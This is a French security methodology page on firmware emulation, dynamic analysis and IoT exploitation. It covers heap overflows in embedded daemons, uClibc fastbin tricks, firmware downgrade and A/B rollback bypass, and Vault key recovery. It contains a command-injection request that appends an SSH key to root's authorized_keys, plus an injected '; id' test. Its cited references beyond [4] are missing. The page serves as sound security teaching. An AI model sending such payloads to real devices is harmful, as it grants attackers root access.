L’émulation du micrologiciel permet d’effectuer une **analyse dynamique** du fonctionnement d’un appareil ou d’un programme individuel. Cette approche peut se heurter à des dépendances matérielles ou liées à l’architecture, mais le transfert du système de fichiers racine ou de binaires spécifiques vers un appareil ayant une architecture et une endianness correspondantes, comme un Raspberry Pi, ou vers une machine virtuelle préconfigurée, peut faciliter la poursuite des tests.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Émulation de binaires individuels

Pour examiner des programmes isolés, il est essentiel d’identifier leur endianness et leur architecture de processeur.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Exemple avec l’architecture MIPS

Pour émuler un binaire destiné à l’architecture MIPS, vous pouvez utiliser la commande :

```bash
file ./squashfs-root/bin/busybox
```

Et pour installer les outils d’émulation nécessaires :

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Pour MIPS (gros-boutiste), utilisez `qemu-mips` ; pour les binaires petit-boutistes, choisissez `qemu-mipsel`.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Émulation de l’architecture ARM

Pour les binaires ARM, le processus est similaire : l’émulateur `qemu-arm` est utilisé.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Émulation complète du système

Des outils comme [Firmadyne](https://github.com/firmadyne/firmadyne), le [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) et d’autres facilitent l’émulation complète du micrologiciel, en automatisant le processus et en contribuant à l’analyse dynamique.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Reconstruire les systèmes de fichiers racine partitionnés et vérifiés pour l’émulation

Si le superbloc SquashFS est lisible, mais que les décalages des inœuds, des répertoires ou de la table des fragments sont impossibles, ne corrigez pas immédiatement `unsquashfs`. Analysez le binaire de démarrage précoce à rebours et reproduisez le graphe de périphériques bloc qu’il crée : les systèmes embarqués peuvent exposer une partition racine nominale, mais construire le véritable système de fichiers à l’aide d’un mappage `dm-linear` qui ajoute des secteurs empruntés à une autre partition. Les vérifications du seul superbloc peuvent réussir alors que tous les blocs de métadonnées suivants sont déplacés.<sup>[[11]](#references)</sup>

Préservez exactement les opérations arithmétiques du micrologiciel. Déterminez notamment si les longueurs sont exprimées en octets, en secteurs de 512 octets ou en pages de 4 Kio ; reproduisez les décalages et les troncatures dans leur ordre d’origine ; et tenez compte des régions de fin dépendantes de la banque dans les configurations A/B. Par exemple, `(partition_bytes >> 12) << 3` tronque d’abord à une limite de 4 Kio, puis exprime le résultat en secteurs de 512 octets ; le remplacer par `partition_bytes // 512` peut décaler l’étendue ajoutée de quelques kilo-octets et corrompre toutes les tables SquashFS en aval.<sup>[[11]](#references)</sup>

Un processus de validation utile consiste à :<sup>[[11]](#references)</sup>

1. Récupérer, pour chaque segment `dm-linear`, le périphérique source, le secteur de départ et la longueur à partir du binaire du vérificateur/init.
2. Concaténer ou mapper les étendues sans modifier leurs règles d’alignement.
3. Si l’extraction échoue toujours, rechercher uniquement dans une petite fenêtre autour de la limite prévue et exiger plusieurs structures de métadonnées valides consécutives, plutôt que de se contenter d’un superbloc plausible.
4. Exécuter un `unsquashfs` non modifié sur l’image reconstruite ; le parcours réussi de tous les répertoires et fragments constitue une preuve plus solide que `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Remplacement contrôlé par l’analyste de dm-verity

Lorsque l’analyste contrôle le noyau QEMU, l’initramfs et les disques virtuels, il est possible de démarrer un système racine modifié en remplaçant le PID 1 de vérification du fournisseur par un petit init lié statiquement. Il s’agit d’une **substitution de la chaîne de démarrage en laboratoire**, et non d’une compromission de dm-verity, de sa signature RSA, de Secure Boot ou d’une clé scellée par TPM.<sup>[[11]](#references)</sup>

Le nouvel init doit reproduire les étapes opérationnelles du démarrage d’origine : monter `devtmpfs`, appeler `setsid()`, connecter `/dev/console` aux descripteurs de fichier 0 à 2, monter `/proc` et `/sys`, attendre le périphérique bloc fourni, monter le système racine modifié en lecture seule, détacher les pseudo-systèmes de fichiers de l’ancienne racine, déplacer le nouveau montage vers `/`, exécuter `chroot`, puis `execve()` l’`/sbin/init` d’origine du micrologiciel. Détacher `/dev`, `/proc` et `/sys` **avant** `MS_MOVE` évite de détacher par inadvertance des points de montage appartenant au nouveau système racine.<sup>[[11]](#references)</sup>

Séparez l’état mutable du périphérique du système racine modifié et immuable. Une superposition qcow2 peut préserver l’état LVM du disque d’origine, tandis qu’un second disque virtio en lecture seule fournit le SquashFS modifié :<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Débogage hors ligne de l’état de l’image

Inspectez l’état persistant en dehors de l’invité lorsque les démarrages lents, les scripts de démarrage destructeurs ou les journaux de console peu fiables rendent l’échec difficile à cerner. N’attachez jamais une superposition utilisée par une machine virtuelle en cours d’exécution ; exposez-la avec `qemu-nbd`, limitez la recherche LVM à la partition NBD visée et désactivez le groupe de volumes avant de la déconnecter.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Pour isoler les pannes de manière reproductible, écrivez des fichiers marqueurs horodatés sur un volume inscriptible stable et vérifiez-les hors ligne ; `/dev/kmsg`, les FIFO et les consoles temporaires peuvent donner de faux négatifs en raison de la limitation du débit ou de l’arrêt prématuré d’un processus. Comparez également les interfaces exactes entre les différentes couches avant de modifier du code sans rapport : `uname -r` et `/lib/modules/`, les fonctionnalités ext4 sur disque et la configuration du noyau, ainsi que la génération de `libGL` de Mesa, l’ABI du pilote DRI et les noms de pilotes dérivés du PCI. Un composant peut être présent et même être chargé avec succès par `dlopen()`, tout en restant inutilisable parce que son consommateur attend une ABI différente.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Analyse dynamique en pratique

À ce stade, l’analyse s’effectue dans l’environnement d’un appareil réel ou émulé. Il est essentiel de conserver un accès au shell du système d’exploitation et au système de fichiers. L’émulation ne reproduit pas toujours parfaitement les interactions matérielles, ce qui nécessite parfois de la redémarrer. L’analyse doit réexaminer le système de fichiers, exploiter les pages Web et les services réseau exposés, et rechercher les vulnérabilités du chargeur d’amorçage. Les tests d’intégrité du micrologiciel sont essentiels pour repérer d’éventuelles vulnérabilités de porte dérobée.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Techniques d’analyse à l’exécution

L’analyse à l’exécution consiste à interagir avec un processus ou un binaire dans son environnement d’exploitation, à l’aide d’outils tels que gdb-multiarch, Frida et Ghidra pour définir des points d’arrêt et repérer les vulnérabilités par fuzzing et d’autres techniques.

Pour les cibles embarquées dépourvues d’un débogueur complet, **copiez un `gdbserver` lié statiquement** sur l’appareil et connectez-vous à distance :<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Cartographie des messages Zigbee / du coprocesseur radio

Dans les concentrateurs IoT, la pile RF est souvent répartie entre un **microcontrôleur radio** et un processus Linux en espace utilisateur. Une méthode efficace consiste à cartographier le cheminement :<sup>[[8]](#references)</sup>

1. **Trame RF** transmise par voie hertzienne
2. **Analyseur côté contrôleur** sur le microcontrôleur radio
3. **Protocole texte série/UART ou TLV** transmis à Linux (par exemple `/dev/tty*`)
4. **Dispatcheur de l’application** dans le démon principal
5. **Gestionnaire spécifique au protocole / machine à états**

Cette architecture crée deux cibles à rétroconcevoir au lieu d’une. Si le contrôleur convertit les trames radio binaires en un protocole textuel tel que `Group,Command,arg1,arg2,...`, retrouvez :

- Les **groupes de messages** et les tables de dispatch
- Les messages pouvant provenir du **réseau** plutôt que du contrôleur lui-même
- Les **champs discriminants propres au fabricant** exacts (par exemple `manufacturer_code` et `cluster_command` de Zigbee)
- Les gestionnaires accessibles uniquement lors des phases **d’appairage**, de découverte ou de téléchargement du micrologiciel/modèle

Pour Zigbee, capturez le trafic d’appairage et vérifiez si l’appareil cible utilise encore la **clé de liaison** par défaut `ZigBeeAlliance09`. Si c’est le cas, l’interception du trafic d’appairage peut révéler la **clé réseau**. Les codes d’installation de Zigbee 3.0 réduisent cette exposition ; indiquez donc si l’appareil testé les impose réellement.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Gestionnaires de protocole propres au fabricant et accessibilité conditionnée par les machines à états finis

Les commandes Zigbee/ZCL propres au fabricant constituent souvent une meilleure cible que les groupes normalisés, car elles alimentent du **code d’analyse personnalisé** et des **machines à états finis** internes dont la validation est moins éprouvée.<sup>[[8]](#references)</sup>

Flux de travail pratique :

- Rétroconcevez le dispatcheur de commandes jusqu’à trouver le **gestionnaire réservé au fabricant**.
- Retrouvez les tables **d’états**, d’**événements**, de **conditions**, d’**actions** et d’**états suivants** de la machine à états finis.
- Identifiez les **états transitoires** qui passent automatiquement à l’étape suivante, ainsi que les branches de nouvelle tentative/d’erreur qui finissent par réinitialiser ou libérer un état contrôlé par l’attaquant.
- Confirmez quels échanges de protocole légitimes sont nécessaires pour placer le démon dans l’état vulnérable, au lieu de supposer que le gestionnaire défectueux est toujours accessible.

Pour les protocoles sensibles au minutage, la retransmission de paquets depuis un framework Python peut être trop lente. Une approche plus fiable consiste à émuler un appareil légitime sur du matériel réel (par exemple un **nRF52840**) avec une pile de protocoles de qualité industrielle, afin d’exposer les bons **points de terminaison**, **attributs** et paramètres de minutage de mise en service.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Catégorie de bogues de téléchargement fragmenté dans les démons embarqués

Une catégorie récurrente de bogues de firmware apparaît dans les **téléchargements fragmentés d’objets binaires, de modèles ou de configurations** :<sup>[[8]](#references)</sup>

1. Le **premier fragment** (`offset == 0`) stocke `ctx->total_size` et alloue `malloc(total_size)`.
2. Les fragments suivants ne valident que les champs **propres au paquet** contrôlés par l’attaquant, tels que `packet_total_size >= offset + chunk_len`.
3. La copie utilise `memcpy(&ctx->buffer[offset], chunk, chunk_len)` sans vérifier que la taille ne dépasse pas la **taille allouée initialement**.

Cela permet à un attaquant d’envoyer :

- Un premier fragment valide avec une taille totale déclarée **petite** afin de forcer une petite allocation sur le tas.
- Un fragment ultérieur avec le **décalage attendu** , mais une valeur `chunk_len` plus élevée.
- Une taille falsifiée propre au paquet qui satisfait les nouvelles vérifications tout en débordant le tampon alloué initialement.

Lorsque le chemin vulnérable est protégé par la logique de mise en service, l’exploitation doit inclure une **émulation suffisante de l’appareil** pour amener la cible à l’état attendu de téléchargement de modèle ou d’objet binaire avant l’envoi des fragments malformés.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Déclencheurs de `free()` pilotés par le protocole

Dans les démons embarqués, le moyen le plus simple de déclencher l’exploitation des métadonnées du tas n’est souvent pas « d’attendre le nettoyage », mais de **forcer le mécanisme de gestion des erreurs du protocole** :<sup>[[8]](#references)</sup>

- Envoyez des fragments de suivi malformés pour faire passer la FSM aux états de **nouvelle tentative** ou d’**erreur** .
- Dépassez le seuil de nouvelles tentatives afin que le démon **réinitialise le contexte** et libère le tampon corrompu.
- Utilisez cet appel prévisible à `free()` pour déclencher des primitives côté allocateur avant que le processus ne plante pour d’autres raisons.

C’est particulièrement utile contre les allocateurs de type **musl/uClibc/dlmalloc** sous Linux embarqué, où la corruption des métadonnées de bloc peut transformer la logique unlink/unbin en primitive d’écriture. Une méthode stable consiste à corrompre un **champ de taille** afin de rediriger le parcours de l’allocateur vers des **faux blocs préparés à l’intérieur du tampon débordé**, au lieu d’écraser immédiatement les pointeurs de listes réels et de provoquer le plantage du processus.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Exploitation de binaires et preuve de concept

Le développement d’une preuve de concept (PoC) pour les vulnérabilités identifiées nécessite une compréhension approfondie de l’architecture cible et de la programmation dans des langages de bas niveau. Les protections d’exécution des binaires sont rares dans les systèmes embarqués, mais lorsqu’elles sont présentes, des techniques comme la programmation orientée retour (ROP) peuvent être nécessaires.

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Notes sur l’exploitation des fastbins de uClibc (Linux embarqué)

- **Fastbins et consolidation :** uClibc utilise des fastbins similaires à ceux de glibc. Une allocation de grande taille ultérieure peut déclencher `__malloc_consolidate()` ; tout faux bloc doit donc réussir les vérifications (taille cohérente, `fd = 0` et blocs voisins considérés comme « utilisés »).<sup>[[6]](#references)</sup>
- **Binaraires non-PIE sous ASLR :** si l’ASLR est activé, mais que le binaire principal est **non-PIE**, les adresses de `.data/.bss` dans le binaire restent stables. Il est possible de viser une région qui ressemble déjà à un en-tête de chunk valide du tas pour faire aboutir une allocation fastbin sur une **table de pointeurs de fonction**.
- **Octet NUL qui interrompt l’analyse :** lors de l’analyse du JSON, un `\x00` dans la charge utile peut interrompre l’analyse tout en conservant les octets contrôlés par l’attaquant qui suivent, pour un pivot de pile ou une chaîne ROP.
- **Shellcode via `/proc/self/mem` :** une chaîne ROP qui appelle `open("/proc/self/mem")`, `lseek()` et `write()` peut placer du shellcode exécutable dans une zone mémoire connue et y effectuer un saut.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Systèmes d’exploitation préparés pour l’analyse de micrologiciels

Des systèmes d’exploitation comme [AttifyOS](https://github.com/adi0x90/attifyos) et [EmbedOS](https://github.com/scriptingxss/EmbedOS) fournissent des environnements préconfigurés pour tester la sécurité des micrologiciels, équipés des outils nécessaires.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Systèmes d’exploitation préparés pour analyser les micrologiciels

- [**AttifyOS**](https://github.com/adi0x90/attifyos) : AttifyOS est une distribution destinée à vous aider à évaluer la sécurité et à effectuer des tests d’intrusion sur les objets connectés (IoT). Elle vous fait gagner beaucoup de temps en fournissant un environnement préconfiguré avec tous les outils nécessaires.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS) : système d’exploitation de test de sécurité embarquée basé sur Ubuntu 18.04, préchargé avec des outils de test de sécurité des micrologiciels.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Attaques par rétrogradation du micrologiciel et mécanismes de mise à jour non sécurisés

Même lorsqu’un fournisseur implémente des contrôles de signature cryptographique pour les images de micrologiciel, **la protection contre le retour à une version antérieure (rétrogradation) est souvent omise**. Lorsque le chargeur d’amorçage ou de récupération vérifie uniquement la signature à l’aide d’une clé publique intégrée, sans comparer la *version* (ou un compteur monotone) de l’image en cours de flashage, un attaquant peut installer légitimement un **micrologiciel plus ancien et vulnérable, portant toujours une signature valide** , et ainsi réintroduire des vulnérabilités corrigées.<sup>[[4]](#references)</sup>

Déroulement typique d’une attaque :

1. **Obtenir une ancienne image signée**
   * La récupérer sur le portail de téléchargement public, le CDN ou le site d’assistance du fournisseur.
   * L’extraire des applications mobiles ou de bureau associées (par exemple dans `assets/firmware/` au sein d’un APK Android).
   * La récupérer dans des dépôts tiers comme VirusTotal, des archives Internet, des forums, etc.
2. **Téléverser ou fournir l’image à l’appareil** via un canal de mise à jour accessible :
   * Interface Web, API d’application mobile, USB, TFTP, MQTT, etc.
   * De nombreux objets connectés grand public exposent des points de terminaison HTTP(S) *sans authentification* qui acceptent des blocs de micrologiciel encodés en Base64, les décodent côté serveur et déclenchent une récupération ou une mise à niveau.
3. Après la rétrogradation, exploiter une vulnérabilité corrigée dans une version plus récente (par exemple un filtre contre l’injection de commandes ajouté ultérieurement).
4. En option, réinstaller la dernière image ou désactiver les mises à jour pour éviter d’être détecté une fois la persistance obtenue.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Exemple : injection de commandes après une rétrogradation

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

Dans le micrologiciel vulnérable (rétrogradé), le paramètre `md5` est directement concaténé à une commande shell sans assainissement, ce qui permet d’injecter des commandes arbitraires (ici, pour activer l’accès root par clé SSH). Les versions ultérieures du micrologiciel ont introduit un filtre de caractères élémentaire, mais l’absence de protection contre la rétrogradation rend cette correction inutile.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Extraction du micrologiciel depuis les applications mobiles

De nombreux fabricants intègrent des images complètes du micrologiciel dans leurs applications mobiles compagnons afin que l’application puisse mettre à jour l’appareil par Bluetooth/Wi-Fi. Ces paquets sont généralement stockés sans chiffrement dans l’APK/APEX, dans des chemins tels que `assets/fw/` ou `res/raw/`. Des outils comme `apktool`, `ghidra`, voire le simple `unzip`, permettent d’extraire des images signées sans toucher au matériel.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Contournement de la protection contre le retour arrière, limitée au programme de mise à jour, dans les conceptions à emplacements A/B

Certains fabricants mettent effectivement en œuvre un **mécanisme de verrouillage progressif** contre la rétrogradation, mais uniquement dans la logique du *programme de mise à jour* (par exemple, une routine UDS sur CAN, une commande de récupération ou un agent OTA en espace utilisateur). Si le **chargeur d’amorçage** ne vérifie ensuite que la signature/le CRC de l’image et fait confiance à la table de partitions ou aux métadonnées de l’emplacement, la protection contre le retour arrière peut toujours être contournée.<sup>[[7]](#references)</sup>

Conception faible typique :

- Les métadonnées du micrologiciel contiennent à la fois un descripteur de version et un **mécanisme de verrouillage de sécurité** / compteur monotone.
- Le programme de mise à jour compare le verrouillage de l’image à une valeur stockée dans le stockage persistant et rejette les anciennes images signées.
- Le chargeur d’amorçage ne **vérifie pas** ce verrouillage et ne vérifie que l’en-tête, le CRC et la signature avant de démarrer l’emplacement sélectionné.
- L’activation de l’emplacement est stockée séparément dans une table de partitions ou un compteur de génération propre à chaque emplacement, et n’est **pas liée cryptographiquement** à l’empreinte exacte du micrologiciel validé.

Cela crée une primitive **valider une image / en démarrer une autre** dans les systèmes à double emplacement. Si l’attaquant peut faire en sorte que le programme de mise à jour désigne l’emplacement B comme cible du prochain démarrage à l’aide d’une image signée actuelle, puis écraser ultérieurement l’emplacement B avant le redémarrage, le chargeur d’amorçage peut tout de même démarrer l’image rétrogradée, car il ne fait confiance qu’aux métadonnées d’emplacement déjà validées.

Scénario d’exploitation courant :

1. Téléverser un micrologiciel **actuel et signé** dans l’emplacement inactif et exécuter la routine normale de validation/basculement afin que la configuration désigne cet emplacement comme prochain emplacement actif.
2. **Ne redémarrez pas encore**. Relancez la routine de préparation/effacement de l’emplacement au cours de la même session.
3. Exploiter l’état d’amorçage périmé ou la logique de sélection d’emplacement périmée afin que le programme de mise à jour efface le **même emplacement physique** qui vient d’être promu.
4. Écrire dans cet emplacement un micrologiciel **plus ancien, mais toujours signé** .
5. Ignorer la routine de validation qui applique le mécanisme de verrouillage et redémarrer directement.
6. Le chargeur d’amorçage sélectionne l’emplacement promu, ne vérifie que la signature/l’intégrité, puis démarre l’ancienne image.

Éléments à rechercher lors de l’analyse inverse des implémentations de mise à jour A/B :

- Sélection de l’emplacement dérivée d’**indicateurs au démarrage** qui ne sont pas actualisés après un basculement réussi.
- Une routine de type `prepare_passive_slot()` qui efface un emplacement en fonction d’un état obsolète plutôt que de la **disposition actuellement validée**.
- Une fonction de type `part_write_layout()` qui ne fait qu’incrémenter un **compteur de génération** / indicateur d’activité sans enregistrer le hachage de l’image validée.
- Des vérifications anti-retour arrière implémentées dans l’espace utilisateur ou le code de mise à jour, mais **pas** dans la ROM, le chargeur d’amorçage ou les étapes du démarrage sécurisé.
- Des routines d’effacement ou de récupération qui laissent l’emplacement marqué comme amorçable même après que son contenu a été supprimé et réécrit.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Liste de contrôle pour évaluer la logique de mise à jour

* Le transport et l’authentification du *point de terminaison de mise à jour* sont-ils suffisamment protégés (TLS et authentification) ?
* L’appareil compare-t-il les **numéros de version** ou un **compteur monotone anti-retour arrière** avant le flashage ?
* L’image est-elle vérifiée au sein d’une chaîne de démarrage sécurisé (par exemple, les signatures sont-elles vérifiées par le code ROM) ?
* Le **chargeur d’amorçage applique-t-il le même mécanisme anti-retour arrière** que le programme de mise à jour, au lieu de vérifier uniquement la signature ou le CRC ?
* Les métadonnées d’activation d’emplacement sont-elles **liées au condensat/à la version du micrologiciel validé**, ou l’emplacement peut-il être modifié après sa promotion ?
* Une fois le changement d’emplacement effectué, l’appareil est-il forcé de redémarrer, ou les routines ultérieures de mise à jour/d’effacement restent-elles accessibles dans la même session ?
* Le code de l’espace utilisateur effectue-t-il des vérifications de cohérence supplémentaires (par exemple, la carte des partitions autorisée, le numéro de modèle) ?
* Les flux de mise à jour *partiels* ou de *sauvegarde* réutilisent-ils la même logique de validation ?

> 💡  Si l’un des éléments ci-dessus manque, la plateforme est probablement vulnérable aux attaques par retour arrière.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Micrologiciels vulnérables pour s’exercer

Pour vous entraîner à découvrir des vulnérabilités dans les micrologiciels, utilisez les projets de micrologiciels vulnérables suivants comme point de départ.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Le projet de micrologiciel de routeur sacrément vulnérable
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Routeur ARM sacrément vulnérable (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Machine virtuelle Azeria Labs 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Appareil IoT sacrément vulnérable (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Comparez une image IoT vulnérable à son équivalent corrigé

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) fournit des images Yocto synthétiques `qemuarm64` avec un profil d’appareil et une faiblesse par image, ainsi que des versions jumelles corrigées à des fins de comparaison.<sup>[[16]](#references)</sup> Il s’agit d’images de laboratoire, **et non de micrologiciels de fabricants** : certains cas dérivés de communications radio transportent des trames applicatives via MQTT ou TCP au lieu d’émuler la radio.<sup>[[17]](#references)</sup> Exécutez-les uniquement dans un environnement isolé et jetable ; n’exposez pas les ports transférés à des réseaux non fiables.<sup>[[16]](#references)</sup>

Pour tester une exploitation par régression, créez une image et son équivalent `-fixed`, puis démarrez-les **l’un après l’autre**, et envoyez la même entrée à chacune.<sup>[[17]](#references)[[18]](#references)</sup> L’équivalent corrigé conserve l’appareil et le service, mais supprime la vulnérabilité ciblée.<sup>[[18]](#references)</sup> `--only-fixed` sélectionne uniquement les images corrigées, et `--firmware` limite la compilation à un identifiant précis.<sup>[[19]](#references)</sup> Docker Compose crée l’image Yocto ; le démarrage sur l’hôte nécessite QEMU et `zstd`, ou `scripts/run-qemu-docker.sh` sur un hôte Linux exécutant Docker.<sup>[[16]](#references)</sup>

Par exemple, depuis la racine du dépôt de référence, comparez le cas d’[injection de commande](../../pentesting-web/command-injection.md) de maintenance MQTT de la prise connectée.<sup>[[17]](#references)</sup> Démarrez l’image vulnérable dans un terminal, puis exécutez le client dans un autre ; arrêtez QEMU avant de démarrer l’image corrigée et répétez la même requête du client.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Le client utilise le port MQTT `1883` redirigé vers l’hôte ; la réponse vulnérable comprend `uid=0(root)`, tandis que l’image corrigée ne doit pas exécuter la commande `id` injectée.<sup>[[17]](#references)[[18]](#references)</sup> Cela permet de vérifier le signal d’exploitation, et pas seulement une détection statique.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Pour connaître d’autres identifiants d’image et des clients de test propres à chaque protocole, consultez le guide des charges utiles pour appareils du projet de référence. Son cas de PLC synthétique redirige le port Modbus/TCP invité `502` vers le port hôte `1502` ; les pages [Modbus](../../network-services-pentesting/pentesting-modbus.md) et [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) présentent les protocoles sous-jacents.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Récupération des clés de déchiffrement du micrologiciel à partir de l’état d’un KMS/Vault embarqué

Lorsqu’une image de mise à jour combine de petites métadonnées en clair avec un grand bloc à haute entropie, analysez d’abord le conteneur avant toute tentative de force brute :<sup>[[1]](#references)</sup>

- Videz les en-têtes, les décalages et les limites de ligne avec `hexdump`, `xxd`, `strings -tx`, `base64 -d` et `binwalk -E`.
- `Salted__` indique généralement un format `enc` OpenSSL : les 8 octets suivants correspondent au sel et les octets restants au texte chiffré.
- Un champ Base64 qui se décode en exactement `256` octets indique fortement qu’il s’agit d’un texte chiffré RSA-2048 contenant un mot de passe de firmware ou une clé de session aléatoire.
- Les données PGP détachées présentes dans le même fichier ne protègent souvent que l’authenticité ; ne supposez pas qu’elles assurent la confidentialité.

Si la recherche statique de clés (`grep`, `strings`, recherches PEM/PGP) échoue, inversez plutôt le **chemin de déchiffrement opérationnel** au lieu de vous contenter de rechercher des clés privées :

- Décompilez le binaire de mise à jour/de gestion et suivez qui lit le blob chiffré, quel utilitaire ou quelle API le déchiffre, et quel nom de clé logique il demande.
- Recherchez dans le système de fichiers racine extrait les données d’état KMS (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), ainsi que les fichiers d’unités et les scripts d’initialisation.
- Considérez les commandes en clair `vault operator unseal ...`, les clés de récupération, les jetons d’amorçage ou les scripts locaux de déverrouillage automatique du KMS comme l’équivalent de clés privées.

Si l’appareil contient le binaire Vault d’origine et son backend de stockage, reproduire cet environnement est généralement plus facile que réimplémenter les mécanismes internes de Vault :

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Avec les privilèges root sur le KMS cloné :

- Rendez les clés Transit exportables uniquement dans le clone isolé : `vault write transit/keys/<name>/config exportable=true`
- Exportez la clé de déchiffrement : `vault read transit/export/encryption-key/<name>`
- Essayez la clé RSA récupérée avec la paire exacte de paramètres de bourrage et de hachage utilisée par le KMS. Un échec du déchiffrement PKCS#1 v1.5 et un échec du déchiffrement OAEP par défaut ne prouvent **pas** que la clé est incorrecte ; de nombreux flux basés sur Vault utilisent OAEP avec SHA-256, tandis que les bibliothèques courantes utilisent SHA-1 par défaut.
- Si la charge utile commence par `Salted__`, reproduisez exactement le KDF OpenSSL du fournisseur (`EVP_BytesToKey`, souvent MD5 sur les appareils anciens) avant de tenter le déchiffrement AES-CBC.

Le problème des « firmwares chiffrés » devient ainsi plus général : **récupérer les clés opérationnelles côté appareil, puis reproduire hors ligne les paramètres exacts de déchiffrement et de dérivation de clé**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Formations et certifications

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Craquer le firmware avec Claude : compétences de niveau senior, autonomie de niveau junior](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Méthodologie de test de sécurité des firmwares](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Piratage pratique de l’IoT : le guide de référence pour attaquer l’Internet des objets](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Exploiter des vulnérabilités zero-day sur du matériel abandonné – Blog de Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
